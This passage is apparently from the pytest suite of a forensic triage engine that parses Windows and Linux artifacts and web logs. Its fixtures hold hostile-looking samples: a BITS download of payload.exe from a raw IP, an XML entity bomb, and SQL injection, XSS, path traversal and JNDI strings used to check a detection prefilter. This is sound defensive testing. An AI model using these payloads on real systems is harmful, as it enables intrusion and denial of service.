    conn.executemany("INSERT INTO Activity VALUES (?,?,?,?,?,?)", activities)
    conn.commit()
    conn.close()


def test_handler_timeline_native(tmp_path):
    """Timeline is parsed natively from ActivitiesCache.db: app decoded from the
    AppId JSON (with the known-folder GUID translated), opened file from Payload,
    epoch timestamps converted, and a staging-dir app flagged suspicious."""
    from artifact_engine.handlers import win_timeline

    cdp = (tmp_path / "Users" / "alice" / "AppData" / "Local"
           / "ConnectedDevicesPlatform" / "L.alice")
    cdp.mkdir(parents=True)
    pf = "{7C5A40EF-A0FB-4BFC-874A-C0F2E0B9FA8E}"      # ProgramFiles(x86) knownfolder
    _make_activitiescache(cdp / "ActivitiesCache.db", [
        ('[{"application":"' + pf + '\\\\Word\\\\winword.exe","platform":"windows_win32"}]',
         5,
         '{"displayText":"report.docx","contentUri":"file:///C:/Users/alice/report.docx"}',
         1700000000, 1700000060, 1700000060),
        ('[{"application":"C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\evil.exe",'
         '"platform":"windows_win32"}]',
         5, '{"displayText":"evil"}', 1700000100, 0, 1700000100),
        ('[{"application":"","platform":"data_boundary"}]', 11,
         "Q0IBclipboardblob", 1700000200, 0, 1700000200),  # clipboard blob -> no content
    ])

    out = tmp_path / "CSVs"
    win_timeline.run(_ctx(tmp_path, out))
    text = (out / "art_win_timeline.csv").read_text(encoding="utf-8")

    # ActivitiesCache holds plain Unix epochs, rendered with tz=utc -> `_utc` header
    assert text.splitlines()[0] == \
        "user,start_utc,end_utc,activity_type,app,content,last_modified_utc,suspicious"
    assert "%ProgramFiles(x86)%\\Word\\winword.exe" in text   # GUID translated
    assert "report.docx" in text and "C:\\Users\\alice\\report.docx" in text
    assert "2023-11-14" in text                               # epoch -> date
    assert "alice" in text
    # the Temp\evil.exe activity is the one flagged
    evil = [ln for ln in text.splitlines() if "evil.exe" in ln][0]
    assert evil.endswith(",yes")


def test_handler_bits_carves_jobs(tmp_path):
    """BITS jobs are carved from the qmgr store: URL paired with the local dest
    that follows it, owner from the path, duplicates counted, and a raw-IP host
    delivering an exe flagged suspicious."""
    from artifact_engine.handlers import win_bits

    def rec(url, dest):
        # URL, a 6-byte gap (null term + length field), then the dest path,
        # all UTF-16LE -- the real record layout the carver targets.
        return (url.encode("utf-16le") + b"\x00\x00" + b"<\x00\x00\x00"
                + dest.encode("utf-16le") + b"\x00\x00")

    blob = (b"\x00\x00\x00\x00"
            + rec("http://edgedl.me.gvt1.com/edgedl/chrome",
                  "C:\\Users\\bob\\AppData\\Local\\Temp\\chrome_BITS_1")
            + b"\xaa\xbb" * 8
            + rec("http://203.0.113.9/payload.exe",
                  "C:\\Users\\bob\\AppData\\Roaming\\svc.exe")
            + b"\xaa\xbb" * 8
            + rec("http://edgedl.me.gvt1.com/edgedl/chrome",     # duplicate -> count 2
                  "C:\\Users\\bob\\AppData\\Local\\Temp\\chrome_BITS_1"))

    dl = tmp_path / "ProgramData" / "Microsoft" / "Network" / "Downloader"
    dl.mkdir(parents=True)
    (dl / "qmgr.db").write_bytes(blob)

    out = tmp_path / "CSVs"
    win_bits.run(_ctx(tmp_path, out))
    text = (out / "art_bits_jobs.csv").read_text(encoding="utf-8")
    lines = text.splitlines()

    assert any("203.0.113.9" in ln and ln.endswith(",yes") for ln in lines)  # raw-IP exe
    assert any("chrome_BITS_1" in ln and ln.endswith(",") for ln in lines)   # legit, not flagged
    chrome = [ln for ln in lines if "chrome_BITS_1" in ln][0]
    assert ",2," in chrome and "bob" in chrome        # deduped with count, owner parsed


def test_timeline_and_bits_manifests_native(tmp_path):
    """Both ship as pure-Python handlers (no external tool section)."""
    from artifact_engine.config import load_config
    from artifact_engine.registry import load_parsers
    ps = {p.id: p for p in load_parsers(load_config().all_parser_dirs)}
    assert ps["art_win_timeline"].tool is None and ps["art_win_timeline"].handler
    assert ps["art_bits_jobs"].tool is None and ps["art_bits_jobs"].handler
    assert ps["art_bits_jobs"].requires == ["ProgramData/Microsoft/Network/Downloader"]


def test_auth_streams_rotations_in_order_with_a_bounded_dedupe(tmp_path, monkeypatch):
    """auth.log rows are attacker-paced (one per failed SSH attempt), so nothing
    may grow with them: the rows stream out and the de-duplication is a window.

    Rotations are read oldest-first, which is both the chronological order and
    what puts a `copytruncate` overlap's repeated lines next to each other."""
    import gzip

    from artifact_engine.handlers import lin_auth
    log = tmp_path / "[root]" / "var" / "log"
    log.mkdir(parents=True)

    def line(day, src):
        return (f"2026-05-{day:02d}T00:00:00+02:00 app01 sshd[1]: "
                f"Failed password for root from {src} port 22 ssh2\n")

    # .10 must sort before .2 (a plain string sort puts it between .1 and .2).
    with gzip.open(log / "auth.log.10.gz", "wt", encoding="utf-8") as fh:
        fh.write(line(1, "1.2.3.4"))
    (log / "auth.log.2").write_text(line(2, "5.6.7.8"), encoding="utf-8")
    # The overlap: these two lines are the tail of .1 and the head of the current
    # file, as a `copytruncate` rotation leaves them.
    (log / "auth.log.1").write_text(line(3, "9.10.11.12") + line(4, "13.14.15.16"),
                                    encoding="utf-8")
    (log / "auth.log").write_text(line(3, "9.10.11.12") + line(4, "13.14.15.16")
                                  + line(5, "17.18.19.20"), encoding="utf-8")

    out = tmp_path / "CSVs"
    lin_auth.run(_ctx(tmp_path, out))
    body = (out / "art_log_auth.csv").read_text(encoding="utf-8").splitlines()[1:]

    sources = [r.split(",")[5] for r in body]
    assert sources == ["1.2.3.4", "5.6.7.8", "9.10.11.12", "13.14.15.16",
                       "17.18.19.20"]                  # chronological, overlap dropped

    # The window is real, not a set that remembers everything: shrink it below the
    # overlap and the repeats stop being recognised.
    monkeypatch.setattr(lin_auth, "_DEDUPE_WINDOW", 1)
    out2 = tmp_path / "CSVs2"
    lin_auth.run(_ctx(tmp_path, out2))
    body2 = (out2 / "art_log_auth.csv").read_text(encoding="utf-8").splitlines()[1:]
    assert len(body2) == 7


def test_cron_log_streams_and_reads_rotations_oldest_first(tmp_path):
    from artifact_engine.handlers import lin_cron_log
    log = tmp_path / "[root]" / "var" / "log"
    log.mkdir(parents=True)
    (log / "cron.10").write_text(
        "Jun 01 00:00:00 srv CROND[1]: (root) CMD (/oldest.sh)\n", encoding="utf-8")
    (log / "cron.2").write_text(
        "Jun 02 00:00:00 srv CROND[2]: (root) CMD (/middle.sh)\n", encoding="utf-8")
    (log / "cron").write_text(
        "Jun 03 00:00:00 srv CROND[3]: (root) CMD (/newest.sh)\n", encoding="utf-8")

    out = tmp_path / "CSVs"
    lin_cron_log.run(_ctx(tmp_path, out))
    body = (out / "art_log_cron.csv").read_text(encoding="utf-8").splitlines()[1:]
    assert [r.split(",")[4] for r in body] == ["/oldest.sh", "/middle.sh", "/newest.sh"]


def test_stream_csv_leaves_no_header_only_file(tmp_path):
    """Same contract as write_csv: a parser that found nothing writes nothing."""
    from artifact_engine.handlers._lincommon import stream_csv
    with stream_csv(tmp_path, "empty.csv", ["a", "b"]):
        pass
    assert not (tmp_path / "empty.csv").exists()
    with stream_csv(tmp_path, "full.csv", ["a", "b"]) as emit:
        emit(["1", "2"])
    assert (tmp_path / "full.csv").read_text(encoding="utf-8").splitlines() == ["a,b", "1,2"]


def test_utmp_is_streamed_not_read_whole(tmp_path):
    """btmp grows one 384-byte record per FAILED login, so its size is the
    attacker's to choose; the parser must not hold the file (or its rows)."""
    import struct

    from artifact_engine.handlers import lin_logins

    def rec(user, host, sec, ut_type=7):
        r = bytearray(384)
        struct.pack_into("<i", r, 0, ut_type)
        r[8:8 + 4] = b"pts0"
        r[44:44 + len(user)] = user.encode()
        r[76:76 + len(host)] = host.encode()
        struct.pack_into("<i", r, 340, sec)
        return bytes(r)

    log = tmp_path / "[root]" / "var" / "log"
    log.mkdir(parents=True)
    # more than one read chunk, so the chunk boundary is exercised
    n = 4096 + 7
    (log / "btmp").write_bytes(b"".join(rec("root", "203.0.113.5", 1780000000 + i)
                                        for i in range(n)))
    out = tmp_path / "CSVs"
    lin_logins.run(_ctx(tmp_path, out))
    body = (out / "art_logins.csv").read_text(encoding="utf-8").splitlines()
    assert len(body) == n + 1                      # header + every record, none lost
    assert body[1] == ("2026-05-28 20:26:40,,,failed,USER_PROCESS,root,pts0,203.0.113.5,"
                       "btmp," + str(Path("[root]/var/log/btmp")))

    # the parser is a generator: nothing is materialised before the caller asks
    import types
    assert isinstance(lin_logins.iter_utmp(log / "btmp"), types.GeneratorType)


def test_xml_entity_bomb_is_refused_by_the_task_and_gpp_parsers(tmp_path):
    """SYSVOL and the on-disk task store are written by whoever owns the DC. A
    ~300-byte file with nested entity definitions expands to gigabytes inside
    ElementTree, which would hang the triage on the analyst's own workstation."""
    import xml.etree.ElementTree as ET

    from artifact_engine.handlers import _xml, win_tasks_disk

    bomb = (b'<?xml version="1.0"?><!DOCTYPE t [\n'
            b' <!ENTITY a "aaaaaaaaaa">\n'
            b' <!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">\n'
            b']><Task><RegistrationInfo><Date>&b;</Date></RegistrationInfo></Task>')

    # unguarded ElementTree really does expand it - the guard is not theatre
    assert len(ET.fromstring(bomb).find("RegistrationInfo/Date").text) == 100

    raised = False
    try:
        _xml.fromstring(bomb)
    except ET.ParseError:
        raised = True
    assert raised
    assert win_tasks_disk._parse_task(bomb) is None      # skipped like a corrupt file

    ok = (rb'<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">'
          rb'<RegistrationInfo><Date>2026-01-02T03:04:05</Date></RegistrationInfo>'
          rb'<Actions><Exec><Command>C:\Windows\System32\cmd.exe</Command>'
          rb'</Exec></Actions></Task>')
    assert win_tasks_disk._parse_task(ok)["created"] == "2026-01-02T03:04:05"


def test_suspicious_columns_are_yes_or_empty_across_every_parser():
    """"Show me everything flagged" is one filter over every CSV -- `suspicious` is
    not blank -- and the per-handler sort key is `r[N] != "yes"`. A parser writing
    `no` for the negative case (auditd_config did, alone) drops all of its rows into
    that filter. Pin the convention at the source so the next parser follows it."""
    import re as _re

    # core/ too, not just handlers/: lateral.py writes its own `suspicious` column
    # into the file the analyst filters BY HAND, and escaped this test for exactly
    # as long as the glob stopped at handlers/.
    pkg = Path(__file__).resolve().parent.parent / "src" / "artifact_engine"
    offenders = []
    for f in sorted(pkg.glob("handlers/*.py")) + sorted(pkg.glob("core/*.py")):
        src = f.read_text(encoding="utf-8")
        if '"suspicious"' not in src:
            continue
        # a literal "no" in the value position of a row append / ternary.
        # A file may legitimately carry OTHER two-valued columns where "no" is a
        # real answer rather than a value that drops every row into the flagged
        # filter (lateral.py's `src_case`). Those opt out by saying so on the
        # line above, which keeps the exemption visible in review.
        lines = src.splitlines()
        for m in _re.finditer(r'else\s+"no"|,\s*"no"\s*\]', src):
            n = src[:m.start()].count(chr(10))          # 0-based index of this line
            context = "\n".join(lines[max(0, n - 2):n + 1])
            if "not `suspicious`" in context:
                continue
            offenders.append(f"{f.name}:{n + 1}")
    assert not offenders, f'parsers writing "no" instead of "" for suspicious: {offenders}'


def test_a_vanished_scratch_dir_costs_one_parser_not_the_run(tmp_path):
    """A parser's private .work_<id> dir disappearing mid-run raised out of
    run_parser, and from inside a pool worker that becomes a BrokenProcessPool --
    it killed a 22-machine case at 130 seconds. On Windows the usual cause is
    antivirus quarantining what the parser just wrote, which hayabusa's base64
    view invites by lifting encoded PowerShell out of the event logs."""
    import shutil as _shutil
    import sys
    import types

    def _selfdestruct(ctx):
        ctx.out.mkdir(parents=True, exist_ok=True)
        (ctx.out / "partial.csv").write_text("a,b" + chr(10) + "1,2" + chr(10),
                                            encoding="utf-8")
        _shutil.rmtree(ctx.out)          # what AV quarantine looks like from here

    p = ParserManifest(id="gone", short="gone", category="Execution",
                       handler="tests._gone_handler:run")
    mod = types.ModuleType("tests._gone_handler")
    mod.run = _selfdestruct
    sys.modules["tests._gone_handler"] = mod
    try:
        res = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    finally:
        del sys.modules["tests._gone_handler"]

    assert res.status == "error", "a vanished scratch dir must be a parser error"
    assert "disappeared" in res.detail, f"unhelpful detail: {res.detail!r}"
    # no marker -> the next run retries instead of trusting output that was taken away
    marker = runner_marker(tmp_path / "CSVs", "gone")
    assert not marker.exists(), "a .done was written for output that never landed"


def test_a_vanished_scratch_dir_names_antivirus_as_the_likely_cause(tmp_path):
    """The message has to point somewhere. "FileNotFoundError" sends the analyst
    looking for a bug in the engine; naming AV sends them to the right place."""
    import shutil as _shutil
    import sys
    import types

    def _selfdestruct(ctx):
        ctx.out.mkdir(parents=True, exist_ok=True)
        _shutil.rmtree(ctx.out)

    p = ParserManifest(id="gone2", short="gone2", category="Execution",
                       handler="tests._gone2_handler:run")
    mod = types.ModuleType("tests._gone2_handler")
    mod.run = _selfdestruct
    sys.modules["tests._gone2_handler"] = mod
    try:
        res = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    finally:
        del sys.modules["tests._gone2_handler"]
    assert "antivirus" in res.detail.lower()


def test_a_failing_parser_carries_its_traceback_back_as_data(tmp_path):
    """run_parser executes in a process-pool worker by default, and a worker's
    logger has no handlers -- so the traceback added in v0.7.1 was written with a
    log call that reached nothing. Measured on a real case: 1208 diagnostic lines
    from the parent, ZERO from workers. It travels as data now, like the errors
    consolidate_unit already returns for the same reason."""
    import sys
    import types

    def _explode(ctx):
        raise MemoryError()

    p = ParserManifest(id="oom", short="oom", category="Execution",
                       handler="tests._oom_handler:run")
    mod = types.ModuleType("tests._oom_handler")
    mod.run = _explode
    sys.modules["tests._oom_handler"] = mod
    try:
        res = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    finally:
        del sys.modules["tests._oom_handler"]

    assert res.status == "error"
    # MemoryError stringifies to "", so the type is the ONLY thing identifying it
    assert "MemoryError" in res.detail
    assert "Traceback" in res.trace, "no traceback came back with the result"
    assert "_explode" in res.trace, "the traceback does not name where it failed"


def test_a_successful_parser_carries_no_traceback(tmp_path):
    """The field must stay empty on the happy path -- a run.json fat with empty
    tracebacks is its own problem."""
    import sys
    import types

    p = ParserManifest(id="fine", short="fine", category="Execution",
                       handler="tests._fine_handler:run")
    mod = types.ModuleType("tests._fine_handler")
    mod.run = lambda ctx: None
    sys.modules["tests._fine_handler"] = mod
    try:
        res = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    finally:
        del sys.modules["tests._fine_handler"]
    assert res.trace == ""


def test_a_failing_parser_reports_the_exception_type(tmp_path):
    """`str(e)` on a KeyError is one quoted token: it reads like a corrupt-evidence
    message when it may be a parser broken on every machine in the case."""
    import sys
    import types

    def _explode(ctx):
        raise KeyError("Computer")

    p = ParserManifest(id="boom", short="boom", category="Execution",
                       handler="tests._boom_handler:run")
    mod = types.ModuleType("tests._boom_handler")
    mod.run = _explode
    sys.modules["tests._boom_handler"] = mod
    try:
        res = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    finally:
        del sys.modules["tests._boom_handler"]
    assert res.status == "error"
    assert "KeyError" in res.detail, f"detail carries no exception type: {res.detail!r}"


def test_fingerprint_follows_the_handler_into_its_shared_helpers():
    """A .done marker never expires, so a fingerprint that misses a dependency
    serves output from a version already known to be broken -- for every case
    already processed, for good. 51 handlers share `_lincommon` and a dozen
    import private helpers from a sibling handler; both edges must be inside the
    digest. Asserted on the closure, not on a hash, so a failure names the
    module that went missing."""
    from artifact_engine.core.runner import _handler_closure

    blob = _handler_closure("artifact_engine.handlers.win_yara:run").decode(
        "utf-8", "replace")
    for reached in ("artifact_engine.handlers._lincommon",     # shared writer
                    "artifact_engine.handlers.lin_yara",       # sibling handler
                    "artifact_engine.core.runner"):            # HandlerSkip
        assert f"\n--{reached}--\n" in blob, f"closure never reaches {reached}"


def test_the_web_report_is_inside_its_handlers_fingerprint():
    """`_web_report.py` is 500 lines of the page an analyst reads, and its own
    docstring told them for six minor versions that editing it needed `--force`.
    That was true before 0.7.0 and false after: the closure reaches it, so the one
    parser that uses it re-runs by itself. A stale instruction here is expensive in
    both directions -- a needless full re-parse, or a change believed not to have
    landed -- so the sentence is pinned to the mechanism rather than trusted."""
    from artifact_engine.core.runner import _handler_closure

    blob = _handler_closure("artifact_engine.handlers.lin_web_metrics:run").decode(
        "utf-8", "replace")
    for reached in ("artifact_engine.handlers._web_report",    # the page itself
                    "artifact_engine.handlers._webcommon",     # the line parser
                    "artifact_engine.handlers._webrules"):     # the attack patterns
        assert f"\n--{reached}--\n" in blob, f"closure never reaches {reached}"


def test_fingerprint_changes_when_a_shared_helper_changes(tmp_path, monkeypatch):
    """The behaviour the closure exists for: edit a helper the handler does not
    name in its own file, and the parser must re-run."""
    from artifact_engine.core import runner

    pkg = tmp_path / "fakepkg"
    (pkg / "handlers").mkdir(parents=True)
    (pkg / "__init__.py").write_text("", encoding="utf-8")
    (pkg / "handlers" / "__init__.py").write_text("", encoding="utf-8")
    helper = pkg / "handlers" / "_shared.py"
    helper.write_text("def write(rows):\n    return rows\n", encoding="utf-8")
    (pkg / "handlers" / "h_one.py").write_text(
        "from fakepkg.handlers._shared import write\n\n"
        "def run(ctx):\n    return write([])\n", encoding="utf-8")

    monkeypatch.syspath_prepend(str(tmp_path))
    monkeypatch.setattr(runner, "_PKG", "fakepkg")
    runner._SRC_CACHE.clear()
    before = runner._handler_closure("fakepkg.handlers.h_one:run")

    helper.write_text("def write(rows):\n    return sorted(rows)\n", encoding="utf-8")
    runner._SRC_CACHE.clear()
    after = runner._handler_closure("fakepkg.handlers.h_one:run")

    assert before != after, "editing a shared helper left the fingerprint untouched"


def test_a_corrupt_done_marker_means_not_cached_rather_than_ending_the_run(tmp_path):
    """is_cached runs before the pools exist, outside any try, so an exception
    here takes down the whole run instead of one parser. A marker half-written
    by a power loss must read as "re-run this", not as a fatal error."""
    from artifact_engine.core import runner
    from artifact_engine.models import ParserManifest

    p = ParserManifest(id="demo", short="demo", category="Execution",
                       handler="artifact_engine.handlers.lin_bash:run")
    runner.marker_path(tmp_path, "demo").write_bytes(b"\xff\xfe\x00broken")
    assert runner.is_cached(p, tmp_path) is False


def test_web_report_credits_db_ip_in_the_page_itself(tmp_path):
    """The country/ASN columns and the map are resolved from db-ip's CC BY 4.0
    lite databases, and CC BY wants the credit where the work is USED -- i.e. in
    the report handed to a client, not only in the repository they never see.
    Assert on the rendered page, not on the template, so the credit cannot be
    lost by a change in how the page is assembled."""
    from artifact_engine.handlers import _web_report

    dest = tmp_path / "web_metrics.html"
    _web_report.render(dest, "HOST-01", "2026-01-01 00:00:00", ["2026-01-01"],
                       [], [], [], tmp_path)
    page = dest.read_text(encoding="utf-8")
    assert "db-ip.com" in page, "the db-ip attribution is missing from the report"
    assert "CC BY 4.0" in page, "the licence the credit is given under is missing"


def test_no_report_template_interpolates_a_value_into_an_inline_handler():
    """`onclick="select('${ip}')"` puts an evidence-derived value into JavaScript
    SOURCE rather than into text. The CLF parser takes the client host as a bare
    non-whitespace token and only validates the X-Forwarded-For branch, so a
    planted access-log line reaches that slot: one apostrophe closes the string
    and the rest of the field executes when the analyst opens the report. Bind
    through `data-*` plus a listener, where the value stays data."""
    import re as _re

    pkg = Path(__file__).resolve().parent.parent / "src" / "artifact_engine"
    offenders = []
    for rel in ("handlers/_web_report.py", "core/lateral_report.py"):
        src = (pkg / rel).read_text(encoding="utf-8")
        assert "<script" in src, (
            f"{rel} carries no template, so this scan proves nothing -- it moved")
        for m in _re.finditer(r'\son\w+="[^"\n]*\$\{', src):
            offenders.append(f"{rel}:{src[:m.start()].count(chr(10)) + 1}")
    assert not offenders, f"inline handler carrying an interpolated value: {offenders}"


def test_both_report_templates_escape_the_same_five_characters():
    """Each report embeds its own esc() in the page it generates, and the comment
    in _web_report.py says the duplication is deliberate: one rule to remember
    rather than two subtly different ones. They drifted anyway -- neither escaped
    `'`, the character that makes an inline handler exploitable -- so pin the
    pair, not either one alone."""
    pkg = Path(__file__).resolve().parent.parent / "src" / "artifact_engine"
    wanted = ["&amp;", "&lt;", "&gt;", "&quot;", "&#39;"]
    for rel in ("handlers/_web_report.py", "core/lateral_report.py"):
        src = (pkg / rel).read_text(encoding="utf-8")
        i = src.find("function esc(")
        if i == -1:
            i = src.find("esc=t=>")
        assert i != -1, f"{rel}: no esc() found in the embedded template"
        body = src[i:i + 300]
        missing = [w for w in wanted if w not in body]
        assert not missing, f"{rel}: esc() never produces {missing}"


def test_auditd_config_flags_only_what_is_wrong(tmp_path):
    from artifact_engine.handlers import lin_auditd_config
    audit = tmp_path / "[root]" / "etc" / "audit"
    audit.mkdir(parents=True)
    (audit / "audit.rules").write_text("-w /etc/passwd -p wa -k identity\n-e 1\n",
                                       encoding="utf-8")
    (audit / "auditd.conf").write_text("write_logs = yes\nlog_file = /var/log/audit/audit.log\n",
                                       encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_auditd_config.run(_ctx(tmp_path, out))
    body = (out / "art_auditd_config.csv").read_text(encoding="utf-8").splitlines()[1:]
    assert body and all(r.endswith(",") for r in body)      # healthy host: nothing flagged


def test_a_locked_output_is_reported_and_not_marked_done(tmp_path, monkeypatch):
    """A parser writes into a private work dir, then its files are moved into the
    category folder. If that move fails -- the analyst has last run's CSV open in
    Excel -- the result is lost; reporting "ok" would also write a .done marker, so
    the next run would skip the parser and the data would stay missing."""
    from artifact_engine.core import runner
    from artifact_engine.models import ParserManifest

    out = tmp_path / "CSVs"
    ctx = ParserContext(evidence=tmp_path, out=out, tools=tmp_path, assets=tmp_path,
                        machine_name="host", volume="live", log=None)

    def handler(c):
        c.out.mkdir(parents=True, exist_ok=True)
        (c.out / "locked.csv").write_text("a,b\n1,2\n", encoding="utf-8")

    import types
    mod = types.ModuleType("_fake_locked_handler")
    mod.run = handler
    monkeypatch.setitem(__import__("sys").modules, "_fake_locked_handler", mod)
    real_replace = runner.os.replace

    def replace(src, dst):
        if str(dst).endswith("locked.csv"):
            raise PermissionError(32, "The process cannot access the file")
        return real_replace(src, dst)

    monkeypatch.setattr(runner.os, "replace", replace)
    p = ParserManifest(id="locked", handler="_fake_locked_handler:run")
    res = runner.run_parser(p, ctx)

    assert res.status == "error"
    assert "locked.csv" in res.detail and "Excel" in res.detail
    assert not runner.marker_path(out, "locked").exists()   # so the next run retries


def test_consolidate_degrades_to_db_when_the_xlsx_is_locked(tmp_path, monkeypatch):
    """The workbook is opened before any table is read. With last run's .xlsx open in
    Excel that raises, and letting it escape left the .db abandoned half built -- an
    empty file that looks like a valid result."""
    from artifact_engine.core import consolidate
    from artifact_engine.core.detector import Machine

    mdir = tmp_path / "host"
    (mdir / "CSVs" / "EventLogs").mkdir(parents=True)
    (mdir / "CSVs" / "EventLogs" / "art_log_auth.csv").write_text(
        "timestamp,event\n2026-05-01T00:00:00+02:00,ssh_accepted\n", encoding="utf-8")
    machine = Machine(name="host", os="linux", collector="uac",
                      profile_id="linux_uac", path=mdir)

    def locked(*a, **kw):
        raise PermissionError(13, "Permission denied")

    monkeypatch.setattr(consolidate.pd, "ExcelWriter", locked)
    consolidate.build(machine)

    db = mdir / "host.db"
    assert db.is_file() and not (mdir / "host.xlsx").exists()
    import sqlite3
    with sqlite3.connect(db) as c:      # the .db is complete, not an empty shell
        tables = [r[0] for r in c.execute("SELECT name FROM sqlite_master WHERE type='table'")]
    assert tables == ["art_log_auth"]


def test_the_prefilter_still_catches_an_uppercase_payload():
    """IGNORECASE was dropped for speed and the haystack is lowercased instead.
    If either half of that pairing is ever undone, attacks in upper or mixed case
    stop being detected -- silently, because a miss looks like benign traffic."""
    from artifact_engine.handlers._webrules import prefilter

    for payload in ("/x?id=1 UNION SELECT 1,2", "/?q=<SCRIPT>alert(1)</SCRIPT>",
                    "/?f=../../ETC/PASSWD", "/?x=${JNDI:ldap://a}",
                    "/?c=Base64_Decode(x)"):
        assert prefilter(payload), f"missed in upper case: {payload}"


def test_every_prefilter_literal_is_lowercase():
    """The pattern is matched case-SENSITIVELY against a lowercased haystack, so an
    uppercase character in the pattern can never match anything. Pinned here
    because the failure is invisible: the rule simply stops firing."""
    import re as _re

    from artifact_engine.handlers._webrules import _PREFILTER

    assert not (_PREFILTER.flags & _re.IGNORECASE), (
        "IGNORECASE is back; prefilter() lowercases already, so this is pure cost")
    upper = [c for c in _PREFILTER.pattern if c.isupper()]
    assert not upper, f"uppercase in a case-sensitive pattern, can never match: {upper}"


def test_a_request_with_escaped_quotes_still_parses():
    """The access-log regex was rewritten as an unrolled loop for speed. Escaped
    quotes inside the request/UA are exactly what the alternation form existed to
    handle, and an attack line is where they show up."""
    from artifact_engine.handlers._webcommon import parse

    line = (r'10.0.0.5 - - [19/May/2026:09:11:17 +0200] '
            r'"GET /a?q=\"x\" HTTP/1.1" 200 5 "-" "curl/8 \"probe\""')
    rec = parse(line)
    assert rec is not None, "a line with escaped quotes no longer parses"
    assert rec.ip == "10.0.0.5"
    assert rec.method == "GET"
    assert rec.status == "200"
    assert "probe" in rec.ua


def test_an_ordinary_line_parses_unchanged():
    from artifact_engine.handlers._webcommon import parse

    rec = parse('10.0.0.5 - - [19/May/2026:09:11:17 +0200] '
                '"GET /index.php?id=1 HTTP/1.1" 200 512 "-" "Mozilla/5.0"')
    assert (rec.ip, rec.method, rec.path, rec.query, rec.status, rec.size) == \
           ("10.0.0.5", "GET", "/index.php", "id=1", "200", "512")


def test_every_declared_handler_exists_and_takes_the_contract():
    """A parser YAML names `module:function`, and nothing resolves it until that
    parser fires on a machine that happens to carry the artifact. A typo, a renamed
    module or a signature that drifted therefore surfaces as one parser quietly
    erroring on one case, months later -- and since `requires` gates the run, the
    parser that never matched is never even tried. Resolve all 62 up front.

    The signature is checked by name, not by calling: every handler takes exactly
    one positional parameter, the ParserContext."""
    import inspect as _inspect

    from artifact_engine.config import load_config
    from artifact_engine.registry import load_parsers

    cfg = load_config(None)
    bad: list[str] = []
    for p in load_parsers(cfg.all_parser_dirs):
        if not p.handler:
            continue
        mod_name, _, func_name = p.handler.partition(":")
        if not func_name:
            bad.append(f"{p.id}: handler {p.handler!r} has no ':function'")
            continue
        try:
            mod = _importlib.import_module(mod_name)
        except Exception as e:                                  # noqa: BLE001
            bad.append(f"{p.id}: cannot import {mod_name}: {type(e).__name__}: {e}")
            continue
        fn = getattr(mod, func_name, None)
        if fn is None:
            bad.append(f"{p.id}: {mod_name} has no {func_name}()")
            continue
        params = [q for q in _inspect.signature(fn).parameters.values()
                  if q.kind in (q.POSITIONAL_ONLY, q.POSITIONAL_OR_KEYWORD)]
        if len(params) != 1:
            bad.append(f"{p.id}: {func_name}{_inspect.signature(fn)} "
                       f"takes {len(params)} positional args, the contract is 1 (ctx)")
    assert not bad, "handlers that do not meet the contract:\n  " + "\n  ".join(bad)


def test_the_graph_reads_csv_names_some_parser_actually_writes():
    """`core/lateral.py` opens parser output by literal filename -- art_evtx_security.csv,
    wtmp.csv, art_log_auth.csv and a dozen more. Nothing connects those strings to the
    parsers that produce them, so renaming an output would not break a test or raise
    an error: the collector would simply find no file, and the graph would come back
    thinner with no indication that a whole evidence source had dropped out. Zero
    edges reads as no lateral movement.

    Pinned by matching the names against what the parser YAMLs declare they write."""
    import re as _re

    from artifact_engine.config import load_config
    from artifact_engine.core import lateral
    from artifact_engine.registry import load_parsers

    src = Path(lateral.__file__).read_text(encoding="utf-8")
    wanted = set(_re.findall(r'"([a-z][a-z0-9_]*\.csv)"', src))
    # lateral writes this one; it is not an input
    wanted.discard("lateral_movement.csv")
    # floor, so a regex that stops matching fails here instead of passing vacuously
    assert len(wanted) >= 7, f"the graph stopped naming its inputs: {sorted(wanted)}"

    produced: set[str] = set()
    for p in load_parsers(load_config(None).all_parser_dirs):
        for spec in (p.outputs or []):
            produced.add(Path(spec.path).name)
        # `short` parsers name their file after the parser id
        produced.add(f"{p.id}.csv")
        # a renamed parser's old table, which the graph still reads on a case
        # parsed before the rename
        produced.update(n for names in p.replaces.values() for n in names)

    missing =sorted(n for n in wanted if n not in produced)
    assert not missing, (
        "the graph reads CSVs no parser declares it writes, so a rename would "
        f"silently empty the graph: {missing}")


import importlib as _importlib


# --------------------------------------------------------------------------- #
# run-summary.json as a contract, not as a by-product
# --------------------------------------------------------------------------- #
def _summary(tmp_path, **kw):
    from artifact_engine.core import report
    return report.build_run_summary(tmp_path, kw.pop("results", []), **kw)


def test_the_summary_says_which_shape_it_is(tmp_path):
    """It is the file anything downstream reads, and its keys have grown without
    notice before (`totals.cached` in v0.7.51). A reader had no way to tell which
    shape it was looking at, nor which build wrote it."""
    from artifact_engine.core import report

    s = _summary(tmp_path)
    assert s["schema_version"] == report.SCHEMA_VERSION
    assert s["engine"]["version"] and s["engine"]["python"] and s["engine"]["os"]


def test_the_documented_schema_version_is_the_one_that_is_written():
    """The number above compares the file with the constant, so both move together
    and the bump itself has no test. What a reader of this contract actually
    consults is ARCHITECTURE, and a version stated there and nowhere measured is
    the shape of number this tree has already had to correct twice (v0.7.86)."""
    from artifact_engine.core import report

    repo = Path(__file__).resolve().parent.parent
    arch = (repo / "docs" / "ARCHITECTURE.md").read_text(encoding="utf-8")
    assert f"It is `{report.SCHEMA_VERSION}` since" in arch, (
        f"ARCHITECTURE states a stale run-summary schema version; "
        f"the code writes {report.SCHEMA_VERSION}")


def test_the_timestamps_are_machine_readable_utc(tmp_path):
    """`generated` says "UTC" in words, which a person reads and a parser
    cannot. Both are kept: this file is read by people AND by what runs next."""
    from datetime import datetime, timedelta, timezone

    began = datetime.now(timezone.utc) - timedelta(seconds=5)
    s = _summary(tmp_path, started_at=began)

    assert s["finished_at"].endswith("Z") and s["started_at"].endswith("Z")
    parsed = datetime.strptime(s["finished_at"], "%Y-%m-%dT%H:%M:%SZ").replace(
        tzinfo=timezone.utc)
    assert abs((parsed - datetime.now(timezone.utc)).total_seconds()) < 120
